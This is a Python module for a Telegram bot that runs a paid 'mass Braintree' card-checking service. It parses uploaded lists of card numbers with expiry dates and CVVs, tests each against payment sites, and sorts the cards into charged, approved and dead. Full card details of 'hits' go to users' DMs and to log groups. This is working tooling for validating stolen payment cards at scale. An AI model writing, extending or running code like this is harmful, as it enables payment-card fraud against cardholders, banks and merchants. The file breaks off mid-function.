from live_emoji import plan_badge, dev_badge
from privacy import protect
import asyncio
import random
import re
import logging
import aiohttp
import time
import string
import os
import psycopg2.extras
from datetime import datetime
from typing import Optional, Tuple, List
from io import BytesIO
from html import escape as html_escape

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# AIOGRAM IMPORTS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
from aiogram import types, F, Router, Bot
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.exceptions import TelegramBadRequest, TelegramForbiddenError
from aiogram.filters.callback_data import CallbackData

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# LOCAL IMPORTS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
from database import (
    is_gate_enabled, get_user_credits, update_credits, update_user_stats,
    get_db_connection, deduct_credits_atomic, increment_lifetime_stats,
    is_owner_user, get_display_name,
)
from bin import get_bin_info
from sub import get_premium_status
from gates.caption import build_caption, build_log_caption, status_badge
from gates.braintree import run_check as run_braintree_check, SITES, DEFAULT_SITE

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CONFIGURATION
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

GATE_NAME = "BRAINTREE AUTH"
MASS_GATE_NAME = "BRAINTREE AUTH | Mass"
GATE_KEY = "mb3"
HIT_LOG_GROUP_ID = (-1004360842523, -1003948653216)
CHARGED_LOG_GROUP_ID = (-1005757062124, -1004348615765)
BOT = "https://t.me/StarkzchkBot"
BUTTON_LOCK_SECONDS = 30
MAX_VALID_CARDS = 10000
MAX_FILE_SIZE = 5 * 1024 * 1024
MAX_CONCURRENCY = 10
CREDIT_PER_CARD = 1

CUSTOM_APPROVED_EMOJI_ID = "6100515480735321747"
CUSTOM_DECLINED_EMOJI_ID = "5273914604752216432"

MB3_SESSIONS = {}
MB3_SESSION_LOCKS = {}

router = Router()

REACTIONS = [
    "airkiss", "blush", "brofist", "celebrate", "cheers", "clap",
    "cool", "cuddle", "dance", "handhold", "happy", "hug",
    "kiss", "laugh", "lick", "love", "nervous", "nom",
    "nuzzle", "nyah", "pat", "peek", "shy", "sip",
    "sleep", "smile", "smug", "sorry", "thumbsup",
    "tickle", "tired", "wave", "wink", "yay", "yes"
]


async def get_anime_gif():
    reaction = random.choice(REACTIONS)
    api_url = f"https://api.otakugifs.xyz/gif?reaction={reaction}"
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(api_url, timeout=10) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    return data.get("url")
    except Exception as e:
        logging.error(f"Error fetching anime gif: {e}")
    return "https://media.giphy.com/media/v1.Y2lkPTc5MGI3NjExM3Z6eXF6eXF6eXF6eXF6eXF6eXF6SZlcD12MV9pbnRlcm5hbF9naWZfYnlfaWQmY3Q9Zw/LdOyjZ7hx5S3yCjQ8I/giphy.gif"


# ── Session GC: prune stale sessions every 10 min ──────────────────────────
import threading as _mb3_threading
import time as _mb3_time
from whitter import trigger_whop_auto_hit
_MB3_SESSION_MAX_AGE = 3600


def _cleanup_mb3_sessions():
    cutoff = _mb3_time.time() - _MB3_SESSION_MAX_AGE
    dead = [sid for sid, s in list(MB3_SESSIONS.items())
            if s.get('status') in ('<b>SUMMARY</b>', '<b>STOPPED</b>') and s.get('start_time', 0) < cutoff]
    for sid in dead:
        MB3_SESSIONS.pop(sid, None)
        MB3_SESSION_LOCKS.pop(sid, None)


def _start_mb3_gc():
    def _loop():
        while True:
            _mb3_time.sleep(600)
            try:
                _cleanup_mb3_sessions()
            except Exception:
                pass
    _mb3_threading.Thread(target=_loop, daemon=True, name='mb3_gc').start()


_start_mb3_gc()

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CALLBACK DATA
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


class Mb3ResultCallback(CallbackData, prefix="mb3r"):
    session_id: str
    result_type: str


class Mb3StopCallback(CallbackData, prefix="mb3s"):
    session_id: str


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CARD EXTRACTION
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

_CARD_PATTERNS = [
    r'(\d{13,19})\s*\|\s*(\d{1,2})\s*\|\s*(\d{2,4})\s*\|\s*(\d{3,4})',
    r'(\d{13,19})\s*/\s*(\d{1,2})\s*/\s*(\d{2,4})\s*/\s*(\d{3,4})',
    r'(\d{13,19})\s*:\s*(\d{1,2})\s*:\s*(\d{2,4})\s*:\s*(\d{3,4})',
    r'(\d{13,19})\s+(\d{1,2})\s+(\d{2,4})\s+(\d{3,4})',
    r'(\d{13,19})\s*=\s*(\d{1,2})\s*=\s*(\d{2,4})\s*=\s*(\d{3,4})',
    r'(\d{13,19})\s*/\s*(\d{1,2})\s*\|\s*(\d{2,4})\s*\|\s*(\d{3,4})',
    r'(\d{13,19})\s\|\s*(\d{1,2})\s*/\s*(\d{2,4})\s*\|\s*(\d{3,4})',
]


def parse_card_details(card_string: str) -> Optional[Tuple[str, str, str, str]]:
    """Parse one 'cc|mm|yy|cvv' string into its parts."""
    card_string = card_string.strip()
    for pattern in _CARD_PATTERNS:
        match = re.search(pattern, card_string)
        if match:
            cc, mm, yy, cvv = match.groups()
            month = mm.zfill(2)
            if len(yy) == 4:
                yy = yy[2:]
            return cc, month, yy, cvv
    return None


def extract_cards_from_text(text: str, default_site: str = DEFAULT_SITE) -> List[Tuple[str, str]]:
    """Return [(card_string, site_key)] found in a text blob.

    A line may start with a site key (e.g. 'kaffn8 4111...|12|29|123') to
    target a specific site for that card; every other card uses default_site.
    """
    cards: List[Tuple[str, str]] = []
    seen = set()

    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue

        site_key = default_site
        tokens = line.split(maxsplit=1)
        if tokens and tokens[0].lower() in SITES:
            site_key = tokens[0].lower()
            line = tokens[1].strip() if len(tokens) > 1 else ""
            if not line:
                continue

        for pattern in _CARD_PATTERNS:
            for match in re.findall(pattern, line):
                cc, mm, yy, cvv = match
                month = mm.zfill(2)
                if len(yy) == 4:
                    yy = yy[2:]
                card_string = f"{cc}|{month}|{yy}|{cvv}"
                key = (card_string, site_key)
                if key not in seen:
                    seen.add(key)
                    cards.append(key)
    return cards


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# HELPERS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


def log_hit_to_mb3(user_id, username, first_name):
    try:
        with open("mb3.txt", "a", encoding="utf-8") as f:
            u_name = username if username else "None"
            f_name = first_name if first_name else "Unknown"
            f.write(f"{user_id}|{u_name}|{f_name}\n")
    except Exception as e:
        logging.error(f"Error writing to mb3.txt: {e}")


def is_session_stopped(session_id: str) -> bool:
    session = MB3_SESSIONS.get(session_id)
    if not session:
        return True
    return session.get('status') == "<b>STOPPED</b>"


def is_buttons_locked(session_id: str) -> bool:
    session = MB3_SESSIONS.get(session_id)
    if not session:
        return False
    elapsed = time.time() - session.get('start_time', 0)
    return elapsed < BUTTON_LOCK_SECONDS


def get_remaining_lock(session_id: str) -> int:
    session = MB3_SESSIONS.get(session_id)
    if not session:
        return 0
    elapsed = time.time() - session.get('start_time', 0)
    remaining = BUTTON_LOCK_SECONDS - elapsed
    return max(0, int(remaining) + 1)


def build_user_link(user_obj) -> str:
    name = html_escape(get_display_name(user_obj.id, user_obj.first_name, user_obj.username, "User"))
    if user_obj.username:
        return f'<a href="https://t.me/{html_escape(user_obj.username)}">{name}</a>'
    return f'<a href="tg://user?id={user_obj.id}">{name}</a>'


def get_user_display(user_obj, plan_name):
    return f"{get_display_name(user_obj.id, user_obj.first_name, user_obj.username, 'User')} ({plan_name})"


async def get_user_plan_name(user_id):
    is_premium, _ = get_premium_status(user_id)
    if is_premium:
        try:
            def _sync_fetch():
                conn = get_db_connection()
                cursor = conn.cursor(cursor_factory=psycopg2.extras.RealDictCursor)
                cursor.execute("SELECT plan FROM receipts WHERE user_id = %s ORDER BY purchased_on DESC LIMIT 1", (user_id,))
                row = cursor.fetchone()
                conn.close()
                return row['plan'].upper() if row else "PREMIUM"
            return await asyncio.to_thread(_sync_fetch)
        except Exception as e:
            logging.error(f"Error fetching plan name: {e}")
        return "PREMIUM"
    else:
        return "FREE"


def luhn_check(card_number: str) -> bool:
    card_number = str(card_number).strip()
    if not card_number.isdigit():
        return False
    total = 0
    reverse_digits = card_number[::-1]
    for i, char in enumerate(reverse_digits):
        digit = int(char)
        if i % 2 == 1:
            digit *= 2
            if digit > 9:
                digit -= 9
        total += digit
    return total % 10 == 0


def is_expired(mm: str, yy: str) -> bool:
    try:
        current_date = datetime.now()
        current_year = current_date.year % 100
        current_month = current_date.month
        exp_year = int(yy)
        exp_month = int(mm)
        if exp_year < current_year:
            return True
        elif exp_year == current_year:
            if exp_month < current_month:
                return True
        return False
    except ValueError:
        return True


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# HIT NOTIFICATIONS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


async def send_hit_log_to_group(bot: Bot, response_msg, user_obj, plan_name, state="charged"):
    """Send the hit log to the hit-log groups (Shopify-style: GIF + log caption)."""
    user_link = build_user_link(user_obj)
    log_user = f"{protect(user_link)} {plan_badge(str(plan_name))}"

    caption = build_log_caption(
        state=state,
        gate=GATE_NAME,
        raw=response_msg,
        user=log_user,
    )

    reply_markup = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="𝐋𝐀𝐍𝐗𝐎 𝐂𝐇𝐊", url=BOT, style="primary",
                              icon_custom_emoji_id="4958869558065627840")]
    ])

    gif_url = await get_anime_gif()
    for group_id in HIT_LOG_GROUP_ID:
        try:
            await bot.send_animation(
                chat_id=group_id,
                animation=gif_url,
                caption=caption,
                parse_mode="HTML",
                reply_markup=reply_markup,
            )
        except Exception as e:
            logging.error(f"[MB3] Error sending hit log to {group_id}: {e}")


async def send_charged_log_to_group(bot: Bot, caption, user_obj):
    """Send the full card caption to the charged log groups (Shopify-style GIF)."""
    user_link = build_user_link(user_obj)
    group_caption = caption.replace(user_link, protect(user_link))
    gif_url = await get_anime_gif()
    for group_id in CHARGED_LOG_GROUP_ID:
        try:
            await bot.send_animation(
                chat_id=group_id,
                animation=gif_url,
                caption=group_caption,
                parse_mode="HTML",
            )
        except Exception as e:
            logging.error(f"[MB3] Error sending charged log to {group_id}: {e}")


async def send_approved_msg_to_user(bot: Bot, cc_formatted, response_msg, bin_data,
                                    user_obj, plan_name, time_take=0.0):
    """Send an approved (live) hit to the user's DM."""
    gif_url = await get_anime_gif()
    user_link = build_user_link(user_obj)
    dev_link = dev_badge()
    user_display = f"{user_link} {plan_badge(str(plan_name))}"

    caption = build_caption(
        state="approved",
        gate=GATE_NAME,
        raw=response_msg,
        card=cc_formatted,
        card_type=bin_data.get("type") or "N/A",
        scheme=bin_data.get("scheme") or "N/A",
        bank=bin_data.get("bank") or "N/A",
        country=f"{bin_data.get('country_emoji', '')} {bin_data.get('country', 'N/A')}".strip(),
        elapsed=time_take,
        user=user_display,
        dev=dev_link,
    )

    try:
        await bot.send_animation(
            chat_id=user_obj.id,
            animation=gif_url,
            caption=caption,
            parse_mode="HTML",
        )
    except (TelegramForbiddenError, TelegramBadRequest) as e:
        logging.warning(f"[MB3] Could not DM approved hit to user {user_obj.id}: {e}")
    except Exception as e:
        logging.error(f"[MB3] Error sending approved message to DM: {e}")

    await asyncio.gather(
        send_hit_log_to_group(bot, response_msg, user_obj, plan_name, state="approved"),
        send_charged_log_to_group(bot, caption, user_obj),
    )


async def send_charged_msg_to_user(bot: Bot, cc_formatted, response_msg, bin_data,
                                   user_obj, plan_name, time_take=0.0):
    """Send a charged hit to the user's DM and auto-pin it."""
    gif_url = await get_anime_gif()
    user_link = build_user_link(user_obj)
    dev_link = dev_badge()
    user_display = f"{user_link} {plan_badge(str(plan_name))}"

    await trigger_whop_auto_hit(cc_formatted, GATE_NAME, True)
    caption = build_caption(
        state="charged",
        gate=GATE_NAME,
        raw=response_msg,
        card=cc_formatted,
        card_type=bin_data.get("type") or "N/A",
        scheme=bin_data.get("scheme") or "N/A",
        bank=bin_data.get("bank") or "N/A",
        country=f"{bin_data.get('country_emoji', '')} {bin_data.get('country', 'N/A')}".strip(),
        elapsed=time_take,
        user=user_display,
        dev=dev_link,
    )

    try:
        sent_msg = await bot.send_animation(
            chat_id=user_obj.id,
            animation=gif_url,
            caption=caption,
            parse_mode="HTML",
        )
        try:
            await bot.pin_chat_message(
                chat_id=user_obj.id,
                message_id=sent_msg.message_id,
                disable_notification=True
            )
        except Exception as pin_err:
            logging.warning(f"[MB3] Could not pin charged card in DM of user {user_obj.id}: {pin_err}")
    except (TelegramForbiddenError, TelegramBadRequest) as e:
        logging.warning(f"[MB3] Could not DM charged hit to user {user_obj.id}: {e}")
    except Exception as e:
        logging.error(f"[MB3] Error sending charged DM: {e}")

    await asyncio.gather(
        send_hit_log_to_group(bot, response_msg, user_obj, plan_name, state="charged"),
        send_charged_log_to_group(bot, caption, user_obj),
    )


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# RESULT FILE
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


def generate_result_file(session: dict, result_type: str, user_obj, plan_name: str) -> Tuple[BytesIO, str, int]:
    if result_type == "charged":
        cards_list = session.get('charged_cards', [])
        type_label = "CHARGED"
        type_emoji = "💎"
    elif result_type == "live":
        cards_list = session.get('approved_cards', [])
        type_label = "APPROVED"
        type_emoji = "✅"
    elif result_type == "dead":
        cards_list = session.get('dead_cards', [])
        type_label = "DEAD"
        type_emoji = "❌"
    else:
        cards_list = (
            session.get('charged_cards', []) +
            session.get('approved_cards', []) +
            session.get('dead_cards', []) +
            session.get('error_cards', [])
        )
        type_label = "ALL"
        type_emoji = "📁"

    total_count = len(cards_list)
    user_display = get_user_display(user_obj, plan_name)

    lines = [
        f"[᯼] GATE ➵ {MASS_GATE_NAME}",
        "━━━━━━━━━━━━━━━━━━━",
        f"   [◈] RESULT ➵ {type_label} {type_emoji}",
        f"   [[] TOTAL ➵ {total_count}",
        "━━━━━━━━━━━━━━━━━━━",
    ]

    if total_count == 0:
        lines.append("⚠️ No cards found for this category")
    else:
        for card_data in cards_list:
            cc = card_data.get('card', 'N/A')
            response = card_data.get('response', 'N/A')
            bin_info = card_data.get('bin_info', {})

            scheme = bin_info.get('scheme', 'N/A')
            bank = bin_info.get('bank', 'N/A')
            country = bin_info.get('country', 'N/A')
            flag = bin_info.get('country_emoji', '')
            country_display = f"{country} {flag}" if flag else country
            site = card_data.get('site', DEFAULT_SITE)

            status = card_data.get('status_label', 'DEAD ❌')

            lines.append(f"Status ➵ {status}")
            lines.append(f"CARD ➵ {cc}")
            lines.append(f"GATE ➵ {MASS_GATE_NAME}")
            lines.append(f"SITE ➵ {site}")
            lines.append(f"RAW ➵ {response}")
            lines.append(f"BRAND ➵ {scheme}")
            lines.append(f"ISSUER ➵ {bank}")
            lines.append(f"COUNTRY ➵ {country_display}")
            lines.append(f"USER ➵ {user_display}")
            lines.append(f"DEV ➵ STARKZ")
            lines.append("━━━━━━━━━━━━━━━━━━━")

    content = "\n".join(lines)
    file_buffer = BytesIO(content.encode('utf-8'))
    file_buffer.seek(0)

    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    type_map = {"charged": "CHARGED", "live": "LIVE", "dead": "DEAD", "all": "ALL"}
    filename = f"LANXOCHK_BRAINTREE_{type_map.get(result_type, 'ALL')}_{timestamp}.txt"

    return file_buffer, filename, total_count


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# BUTTONS & PROGRESS MESSAGE
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


def get_result_buttons(session_id: str, is_running: bool = True) -> dict:
    session = MB3_SESSIONS.get(session_id, {})
    approved_count = session.get('approved', 0)
    dead_count = session.get('dead', 0)
    charged_count = session.get('charged', 0)
    checked_count = session.get('checked', 0)

    buttons = [
        [
            {
                "text": f"APPROVED ({approved_count})",
                "callback_data": Mb3ResultCallback(session_id=session_id, result_type="live").pack(),
                "style": "success",
            },
            {
                "text": f"DECLINED ({dead_count})",
                "callback_data": Mb3ResultCallback(session_id=session_id, result_type="dead").pack(),
                "style": "danger",
            },
        ],
        [
            {
                "text": f"CHARGED ({charged_count})",
                "callback_data": Mb3ResultCallback(session_id=session_id, result_type="charged").pack(),
                "style": "primary",
            },
            {
                "text": f"TOTAL ({checked_count})",
                "callback_data": Mb3ResultCallback(session_id=session_id, result_type="all").pack(),
                "style": "primary",
            },
        ],
    ]

    if is_running:
        buttons.append([
            {
                "text": "STOP SESSION",
                "callback_data": Mb3StopCallback(session_id=session_id).pack(),
                "style": "danger",
            }
        ])

    return {"inline_keyboard": buttons}


def _progress_text(session: dict) -> str:
    elapsed = time.time() - session['start_time']
    minutes = int(elapsed // 60)
    seconds = int(elapsed % 60)
    elapsed_str = f"{minutes}m {seconds}s" if minutes > 0 else f"{seconds}s"

    if session['status'] == "<b>CHECKING...</b>":
        status_icon = "<tg-emoji emoji-id=\"5258077393884562645\">⬜️</tg-emoji>"
    elif session['status'] == "<b>STOPPED</b>":
        status_icon = "<tg-emoji emoji-id=\"5247149163132493357\">⛔️</tg-emoji>"
    else:
        status_icon = "<tg-emoji emoji-id=\"6253754970349243649\">✨</tg-emoji>"

    status_text = f"<b>{session['status']}</b>"

    return (
        f"<a href='https://t.me/btcbuoy'>[᯼]</a> <b>GATE ➵</b> <b>{MASS_GATE_NAME}</b>\n"
        f"━━━━━━━━━━━━━━\n"
        f"      <a href='https://t.me/btcbuoy'>[◈]</a> <b>Status ➵</b> {status_text} {status_icon}\n"
        f"      <a href='https://t.me/btcbuoy'>[[]</a> <b>Session ID ➵</b> <code>{session['session_id']}</code>\n"
        f"━━━━━━━━━━━━━━\n"
        f"<b>CHECKED ➵</b> <code>「 {session['checked']}/{session['total']} 」</code>\n"
        f"♘ <b>APPROVED ➵</b> <b>{session['approved']} </b><tg-emoji emoji-id=\"{CUSTOM_APPROVED_EMOJI_ID}\">✅</tg-emoji>\n"
        f"♞ <b>CHARGED ➵</b> <b>{session['charged']} </b><tg-emoji emoji-id=\"5427168083074628963\">💎</tg-emoji>\n"
        f"<b>DECLINED ➵</b> <b>{session['dead']} </b><tg-emoji emoji-id=\"{CUSTOM_DECLINED_EMOJI_ID}\">❌</tg-emoji>\n"
        f"<b>ERROR ➵</b> <b>{session['errors']} </b><tg-emoji emoji-id=\"6255910249362885846\">⚠️</tg-emoji>\n"
        f"<b>Elapsed ➵</b> <b>{elapsed_str}</b> <tg-emoji emoji-id=\"5258419835922030550\">🕔</tg-emoji>\n"
        f"<b>DEV ➵</b> <a href='https://t.me/btcbuoy'>STARKZ</a> <tg-emoji emoji-id=\"5260681660189408650\">🏆</tg-emoji>"
    )


async def update_progress_message(bot: Bot, session_id):
    session = MB3_SESSIONS.get(session_id)
    if not session:
        return

    current_time = time.time()
    last_update = session.get('last_update_time', 0)
    is_finished = session['status'] == "<b>SUMMARY</b>"
    is_stopped = session['status'] == "<b>STOPPED</b>"

    if not is_finished and not is_stopped and (current_time - last_update) < 1.0:
        return

    text = _progress_text(session)

    if session.get('last_text') == text:
        return

    if session_id not in MB3_SESSION_LOCKS:
        MB3_SESSION_LOCKS[session_id] = asyncio.Lock()

    async with MB3_SESSION_LOCKS[session_id]:
        if session.get('last_text') == text:
            return

        is_running = session['status'] == "<b>CHECKING...</b>"
        reply_markup = get_result_buttons(session_id, is_running=is_running)

        try:
            await bot.edit_message_text(
                chat_id=session['chat_id'],
                message_id=session['msg_id'],
                text=text,
                parse_mode="HTML",
                reply_markup=reply_markup,
                disable_web_page_preview=True
            )
            session['last_text'] = text
            session['last_update_time'] = current_time
        except TelegramBadRequest as e:
            if "message is not modified" not in str(e).lower() and "message to edit not found" not in str(e).lower():
                logging.error(f"[MB3] Error updating progress: {e}")
        except Exception as e:
            logging.error(f"[MB3] Error updating progress: {e}")


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CALLBACK HANDLERS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


@router.callback_query(Mb3ResultCallback.filter())
async def handle_result_callback(callback: types.CallbackQuery, callback_data: Mb3ResultCallback):
    try:
        session_id = callback_data.session_id
        result_type = callback_data.result_type

        session = MB3_SESSIONS.get(session_id)
        if not session:
            await callback.answer("⚠️ Session expired", show_alert=True)
            return
        if callback.from_user.id != session.get('user_id'):
            await callback.answer("❌ No permission", show_alert=True)
            return

        if is_buttons_locked(session_id):
            remaining = get_remaining_lock(session_id)
            await callback.answer(f"⏳ Please wait {remaining} seconds before using buttons", show_alert=True)
            return

        count = 0
        if result_type == "charged":
            count = len(session.get('charged_cards', []))
        elif result_type == "live":
            count = len(session.get('approved_cards', []))
        elif result_type == "dead":
            count = len(session.get('dead_cards', []))
        else:
            count = (
                len(session.get('charged_cards', [])) +
                len(session.get('approved_cards', [])) +
                len(session.get('dead_cards', [])) +
                len(session.get('error_cards', []))
            )

        if count == 0:
            type_names = {"charged": "Charged", "live": "Live", "dead": "Dead", "all": ""}
            await callback.answer(f"❌ No {type_names.get(result_type, '')} cards found", show_alert=True)
            return

        await callback.answer("📦 Generating report...", show_alert=False)

        user_obj = session.get('user_obj')
        plan_name = session.get('plan_name', 'FREE')
        user_msg_id = session.get('user_msg_id')

        file_buffer, filename, total_count = generate_result_file(session, result_type, user_obj, plan_name)
        file_content = file_buffer.read()
        file_buffer.seek(0)

        type_emojis = {"charged": "💎", "live": "✅", "dead": "❌", "all": "📁"}
        type_labels = {"charged": "CHARGED", "live": "APPROVED", "dead": "DEAD", "all": "ALL"}

        caption = (
            f"<b>RESULT TYPE ➵ {type_labels.get(result_type, 'All')} {type_emojis.get(result_type, '📁')}</b>\n"
            f"<b>TOTAL CARDS ➵ {total_count}</b>\n"
            f"<b>GATE ➵ {MASS_GATE_NAME}</b>"
        )

        document = types.BufferedInputFile(file=file_content, filename=filename)

        try:
            await callback.bot.send_document(
                chat_id=callback.message.chat.id,
                document=document,
                caption=caption,
                parse_mode="HTML",
                reply_to_message_id=user_msg_id
            )
        except TelegramBadRequest as e:
            if "message to reply not found" in str(e).lower():
                await callback.message.answer_document(document=document, caption=caption, parse_mode="HTML")
            else:
                raise

    except Exception as e:
        logging.error(f"[MB3] Error handling result callback: {e}", exc_info=True)
        try:
            await callback.message.answer(f"❌ Error: <code>{str(e)[:50]}</code>", parse_mode="HTML")
        except Exception:
            pass


@router.callback_query(Mb3StopCallback.filter())
async def handle_stop_callback(callback: types.CallbackQuery, callback_data: Mb3StopCallback):
    try:
        session_id = callback_data.session_id
        session = MB3_SESSIONS.get(session_id)
        if not session:
            await callback.answer("⚠️ Session expired", show_alert=True)
            return
        if callback.from_user.id != session.get('user_id'):
            await callback.answer("❌ No permission", show_alert=True)
            return

        if is_buttons_locked(session_id):
            remaining = get_remaining_lock(session_id)
            await callback.answer(f"⏳ Please wait {remaining} seconds before using buttons", show_alert=True)
            return

        if session['status'] != "<b>CHECKING...</b>":
            await callback.answer("ℹ️ Not running", show_alert=True)
            return

        session['status'] = "<b>STOPPED</b>"
        logging.info(f"🛑 [MB3] Stop signal sent")

        cancelled_count = 0
        for task in session.get('tasks', []):
            if not task.done():
                task.cancel()
                cancelled_count += 1

        await callback.answer("🛑 Stopping...", show_alert=False)
        logging.info(f"🛑 [MB3] Cancelled {cancelled_count} tasks")

        session['last_text'] = ""
        await update_progress_message(callback.bot, session_id)

    except Exception as e:
        logging.error(f"[MB3] Error handling stop callback: {e}", exc_info=True)
        try:
            await callback.answer("❌ Error stopping", show_alert=True)
        except Exception:
            pass


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CARD PROCESSING
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


async def process_single_card(session_id, cc_formatted, cc_num, site_key, user_id, bot, user_obj, plan_name):
    check_started = time.time()
    session = MB3_SESSIONS.get(session_id)
    if not session or is_session_stopped(session_id):
        return

    raw_status = "ERROR"
    response_msg = "Unknown Error"

    try:
        api_result = await asyncio.to_thread(run_braintree_check, cc_formatted, site_key)
        raw_status = (api_result.get("raw_status") or api_result.get("status") or "ERROR").upper()
        response_msg = str(api_result.get("response") or api_result.get("message") or "Unknown Error")
    except asyncio.TimeoutError:
        raw_status = "ERROR"
        response_msg = "Timeout"
    except Exception as e:
        raw_status = "ERROR"
        response_msg = f"Connection Error: {e}"
        logging.error(f"[MB3] {cc_formatted} -> {e}")

    if is_session_stopped(session_id):
        return

    try:
        bin_data = await get_bin_info(cc_num[:6])
    except Exception:
        bin_data = {}

    if is_session_stopped(session_id):
        return

    logging.info(f"[MB3] {cc_formatted} | {raw_status} | {response_msg} | site={site_key}")

    session['checked'] += 1

    elapsed = time.time() - check_started
    card_result_data = {
        'time_take': elapsed,
        'card': cc_formatted,
        'response': response_msg,
        'bin_info': bin_data,
        'site': site_key,
        'status_label': "DEAD ❌",
        'timestamp': datetime.now().isoformat()
    }

    if raw_status in ("APPROVED", "LIVE"):
        card_result_data['status_label'] = "CHARGED 💎" if raw_status == "APPROVED" else "APPROVED ✅"
        await asyncio.gather(
            asyncio.to_thread(update_user_stats, user_id, True),
            asyncio.to_thread(increment_lifetime_stats, user_id,
                              1 if raw_status == "APPROVED" else 0,
                              1 if raw_status == "LIVE" else 0, 0),
            asyncio.to_thread(deduct_credits_atomic, user_id, CREDIT_PER_CARD),
        )

        if is_session_stopped(session_id):
            return

        if raw_status == "APPROVED":
            session['charged'] += 1
            session['charged_cards'].append(card_result_data)
            await asyncio.gather(
                asyncio.to_thread(log_hit_to_mb3, user_id, user_obj.username,
                                  get_display_name(user_obj.id, user_obj.first_name, user_obj.username, "User")),
                send_charged_msg_to_user(bot, cc_formatted, response_msg, bin_data,
                                         user_obj, plan_name, elapsed),
            )
        else:
            session['approved'] += 1
            session['approved_cards'].append(card_result_data)
            await send_approved_msg_to_user(bot, cc_formatted, response_msg, bin_data,
                                            user_obj, plan_name, elapsed)

    elif raw_status in ("DECLINED", "DEAD"):
        session['dead'] += 1
        session['dead_cards'].append(card_result_data)
        await asyncio.gather(
            asyncio.to_thread(update_user_stats, user_id, False),
            asyncio.to_thread(increment_lifetime_stats, user_id, 0, 0, 1),
            asyncio.to_thread(deduct_credits_atomic, user_id, CREDIT_PER_CARD),
        )

    else:
        session['errors'] += 1
        session['error_cards'].append(card_result_data)
        await asyncio.gather(
            asyncio.to_thread(update_user_stats, user_id, False),
            asyncio.to_thread(deduct_credits_atomic, user_id, CREDIT_PER_CARD),
        )

    if is_session_stopped(session_id):
        return
    if session['checked'] % 25 == 0 or session['checked'] == session['total']:
        await update_progress_message(bot, session_id)


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MAIN COMMAND
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


@router.message(F.text.startswith("/mb3"))
async def mb3_command(message: types.Message):
    if not await asyncio.to_thread(is_gate_enabled, GATE_KEY):
        await message.reply(
            "🚧 <b>Mass Braintree is under Maintenance.</b>\n"
            "<b>Will be back in some time.</b>",
            parse_mode="HTML"
        )
        return

    user = message.from_user
    user_id = user.id
    bot = message.bot

    is_premium, _ = get_premium_status(user_id)
    if not is_premium:
        await message.reply(
            "<b>💎 PLEASE UPGRADE YOUR PLAN TO USE THIS FEATURE.</b>\n\n👉 <b>USE /plan TO UPGRADE.</b>",
            parse_mode="HTML"
        )
        return

    for session_data in list(MB3_SESSIONS.values()):
        if session_data.get('user_id') == user_id and session_data.get('status') == "<b>CHECKING...</b>":
            await message.reply(
                "⚠️ <b>Active Session</b>\n\n"
                "You have a check running.\n"
                "Use the <b>🛑 Stop</b> button to stop it.",
                parse_mode="HTML"
            )
            return

    raw_text = ""
    site_key = DEFAULT_SITE

    parts = message.text.split()
    if len(parts) > 1:
        if parts[1].lower() in SITES:
            site_key = parts[1].lower()
            raw_text += " ".join(parts[2:]) + " "
        else:
            raw_text += " ".join(parts[1:]) + " "

    if message.reply_to_message:
        replied_msg = message.reply_to_message
        if replied_msg.text:
            raw_text += replied_msg.text + " "
        elif replied_msg.caption:
            raw_text += replied_msg.caption + " "

    document = message.document
    if not document and message.reply_to_message and message.reply_to_message.document:
        document = message.reply_to_message.document

    if document:
        if document.file_size > MAX_FILE_SIZE:
            await message.reply("❌ File too large. Max 5MB.")
            return
        try:
            file = await bot.get_file(document.file_id)
            byte_io = await bot.download_file(file.file_path)
            raw_text += byte_io.read().decode('utf-8', errors='ignore')
        except Exception as e:
            await message.reply(f"❌ Error reading file: {e}")
            return

    if not raw_text.strip():
        await message.reply(
